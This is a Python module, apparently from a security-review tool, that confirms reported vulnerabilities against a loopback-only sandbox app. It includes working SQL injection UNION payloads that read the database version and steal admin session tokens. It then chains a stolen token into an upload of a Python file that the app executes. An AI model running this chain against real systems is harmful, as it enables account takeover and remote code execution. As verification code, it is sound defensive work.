from __future__ import annotations

import re
import secrets
import time
from dataclasses import dataclass
from typing import Any
from urllib.parse import urlparse

import requests


class ProbeTimeout(RuntimeError):
    pass


@dataclass
class ProbeOutcome:
    verified: bool
    evidence: list[dict[str, Any]]
    token: str | None = None


class ProbeRunner:
    """封闭的固定探针集合：只访问沙箱回环地址，不生成任意命令或 WebShell。"""

    def __init__(
        self,
        base_url: str,
        session: requests.Session,
        *,
        probe_timeout: float = 30.0,
        http_timeout: float = 5.0,
    ) -> None:
        parsed = urlparse(base_url)
        if parsed.scheme != "http" or parsed.hostname not in {"127.0.0.1", "localhost", "::1"}:
            raise ValueError("探针只允许访问回环地址")
        self.base_url = base_url.rstrip("/")
        self.session = session
        self.deadline = time.monotonic() + max(1.0, probe_timeout)
        self.http_timeout = max(0.5, http_timeout)

    def _remaining(self) -> float:
        remaining = self.deadline - time.monotonic()
        if remaining <= 0:
            raise ProbeTimeout("探针阶段超时")
        return remaining

    def _request(self, method: str, path: str, **kwargs: Any) -> requests.Response:
        remaining = self._remaining()
        timeout = (min(2.0, remaining), min(self.http_timeout, remaining))
        return self.session.request(
            method,
            f"{self.base_url}{path}",
            timeout=timeout,
            allow_redirects=False,
            **kwargs,
        )

    @staticmethod
    def _response_body(response: requests.Response) -> Any:
        try:
            return response.json()
        except ValueError:
            return response.text[:2000]

    @staticmethod
    def _redact(value: Any, secrets: list[str]) -> Any:
        if isinstance(value, str):
            for secret in secrets:
                if secret:
                    value = value.replace(secret, "[REDACTED]")
            return value
        if isinstance(value, dict):
            return {
                key: "[REDACTED]" if str(key).lower() in {"authorization", "token"} else ProbeRunner._redact(item, secrets)
                for key, item in value.items()
            }
        if isinstance(value, list):
            return [ProbeRunner._redact(item, secrets) for item in value]
        return value

    def _evidence(
        self,
        label: str,
        method: str,
        path: str,
        *,
        query: dict[str, str] | None = None,
        headers: dict[str, str] | None = None,
        body: Any = None,
        response: requests.Response | None = None,
        error: str | None = None,
        note: str = "",
        secrets: list[str] | None = None,
    ) -> dict[str, Any]:
        secrets = secrets or []
        request_record: dict[str, Any] = {
            "method": method,
            "path": path,
            "query": self._redact(query or {}, secrets),
            "headers": self._redact(headers or {}, secrets),
            "body": self._redact(body, secrets),
        }
        item: dict[str, Any] = {
            "kind": "http",
            "label": label,
            "request": request_record,
            "note": note,
        }
        if response is not None:
            item["response"] = {
                "status": response.status_code,
                "body": self._redact(self._response_body(response), secrets),
            }
        if error:
            item["error"] = error
        return item

    @staticmethod
    def _version_from(response: requests.Response) -> str | None:
        if response.status_code != 200:
            return None
        try:
            items = response.json().get("items") or []
        except (ValueError, AttributeError):
            return None
        for item in items:
            value = str(item.get("order_no") or "")
            if re.fullmatch(r"\d+\.\d+(?:\.\d+)?", value):
                return value
        return None

    @staticmethod
    def _token_from(response: requests.Response) -> str | None:
        if response.status_code != 200:
            return None
        try:
            items = response.json().get("items") or []
        except (ValueError, AttributeError):
            return None
        for item in items:
            value = str(item.get("order_no") or "")
            if re.fullmatch(r"[0-9a-f]{32,128}", value):
                return value
        return None

    def verify_sql_injection(self) -> ProbeOutcome:
        evidence: list[dict[str, Any]] = []
        version_payload = (
            "__no_such_order__' UNION SELECT sqlite_version(), 'probe', 0, 'ok' -- "
        )
        token_payload = (
            "__no_such_order__' UNION SELECT token, 'admin', 0, 'active' "
            "FROM admin_sessions -- "
        )
        token: str | None = None
        version_ok = False
        admin_ok = False
        try:
            version_response = self._request(
                "GET", "/api/orders/search", params={"order_no": version_payload}
            )
            version = self._version_from(version_response)
            version_ok = version is not None
            evidence.append(
                self._evidence(
                    "SQL 注入读取 SQLite 版本",
                    "GET",
                    "/api/orders/search",
                    query={"order_no": version_payload},
                    response=version_response,
                    note=f"观察到的数据库版本：{version}" if version else "未观察到预期的版本特征。",
                    secrets=[token or ""],
                )
            )
            token_response = self._request(
                "GET", "/api/orders/search", params={"order_no": token_payload}
            )
            token = self._token_from(token_response)
            evidence.append(
                self._evidence(
                    "UNION 查询读取本次沙箱的管理员会话令牌",
                    "GET",
                    "/api/orders/search",
                    query={"order_no": token_payload},
                    response=token_response,
                    note="响应中的合成令牌已脱敏。" if token else "未取得符合格式的合成令牌。",
                    secrets=[token or ""],
                )
            )
            if token:
                admin_response = self._request(
                    "GET",
                    "/api/admin/me",
                    headers={"Authorization": f"Bearer {token}"},
                )
                try:
                    admin_body = admin_response.json()
                except ValueError:
                    admin_body = {}
                admin_ok = (
                    admin_response.status_code == 200
                    and admin_body.get("role") == "admin"
                )
                evidence.append(
                    self._evidence(
                        "使用注入取得的令牌访问管理接口",
                        "GET",
                        "/api/admin/me",
                        headers={"Authorization": f"Bearer {token}"},
                        response=admin_response,
                        note="令牌已脱敏；仅确认本次沙箱内管理会话有效。",
                        secrets=[token],
                    )
                )
        except (requests.RequestException, ProbeTimeout) as exc:
            evidence.append(
                self._evidence(
                    "SQL 注入探针执行失败",
                    "GET",
                    "/api/orders/search",
                    error=type(exc).__name__,
                    note="探针只访问当前沙箱回环地址。",
                )
            )
        verified = bool(version_ok and token and admin_ok)
        return ProbeOutcome(verified=verified, evidence=evidence, token=token if verified else None)

    def verify_upload(self, token: str | None) -> ProbeOutcome:
        nonce = secrets.token_hex(12)
        stem = f"poc_probe_{nonce[:10]}"
        filename = f"{stem}.py"
        probe_source = (
            "def probe():\n"
            f"    return {{\"marker\": \"{nonce}\"}}\n"
        )
        evidence: list[dict[str, Any]] = []
        header = {"Authorization": f"Bearer {token or ''}"}
        if not token:
            evidence.append(
                self._evidence(
                    "任意文件上传探针未执行",
                    "POST",
                    "/api/admin/upload",
                    headers=header,
                    note="没有先通过 SQL 注入取得本次沙箱的管理令牌，无法验证受保护上传入口。",
                    secrets=[token or ""],
                )
            )
            return ProbeOutcome(verified=False, evidence=evidence)

        try:
            upload_response = self._request(
                "POST",
                "/api/admin/upload",
                headers=header,
                files={"file": (filename, probe_source.encode("utf-8"), "text/x-python")},
            )
            upload_ok = upload_response.status_code == 200
            evidence.append(
                self._evidence(
                    "上传无害 Python 探针文件",
                    "POST",
                    "/api/admin/upload",
                    headers=header,
                    body={"filename": filename, "content": probe_source},
                    response=upload_response,
                    note="该文件只定义一个返回随机 nonce 的 probe()，不包含命令执行接口。",
                    secrets=[token],
                )
            )
            if upload_ok:
                invoke_response = self._request(
                    "POST", f"/api/admin/plugins/{stem}/invoke", headers=header
                )
                try:
                    invoke_body = invoke_response.json()
                except ValueError:
                    invoke_body = {}
                marker = (
                    (invoke_body.get("result") or {}).get("marker")
                    if isinstance(invoke_body, dict)
                    else None
                )
                marker_ok = invoke_response.status_code == 200 and marker == nonce
                evidence.append(
                    self._evidence(
                        "通过插件入口触发探针并校验 nonce",
                        "POST",
                        f"/api/admin/plugins/{stem}/invoke",
                        body={"plugin": stem},
                        headers=header,
                        response=invoke_response,
                        note="nonce 匹配即证明上传内容进入代码执行路径。" if marker_ok else "未观察到预期 nonce。",
                        secrets=[token],
                    )
                )
            else:
                marker_ok = False
        except (requests.RequestException, ProbeTimeout) as exc:
            marker_ok = False
            evidence.append(
                self._evidence(
                    "任意文件上传探针执行失败",
                    "POST",
                    "/api/admin/upload",
                    headers=header,
                    error=type(exc).__name__,
                    note="探针只访问当前沙箱回环地址。",
                    secrets=[token],
                )
            )
        return ProbeOutcome(verified=bool(marker_ok), evidence=evidence, token=None)

    def verify_findings(self, findings: list[dict[str, Any]]) -> None:
        by_category = {finding.get("category"): finding for finding in findings}
        token: str | None = None
        if "sql_injection" in by_category:
            sql_outcome = self.verify_sql_injection()
            target = by_category["sql_injection"]
            target["evidence"] = list(sql_outcome.evidence)
            target["status"] = "Verified" if sql_outcome.verified else "Unverified"
            if sql_outcome.verified:
                token = sql_outcome.token
        if "unrestricted_file_upload" in by_category:
            upload_outcome = self.verify_upload(token)
            target = by_category["unrestricted_file_upload"]
            target["evidence"] = list(upload_outcome.evidence)
            target["status"] = "Verified" if upload_outcome.verified else "Unverified"
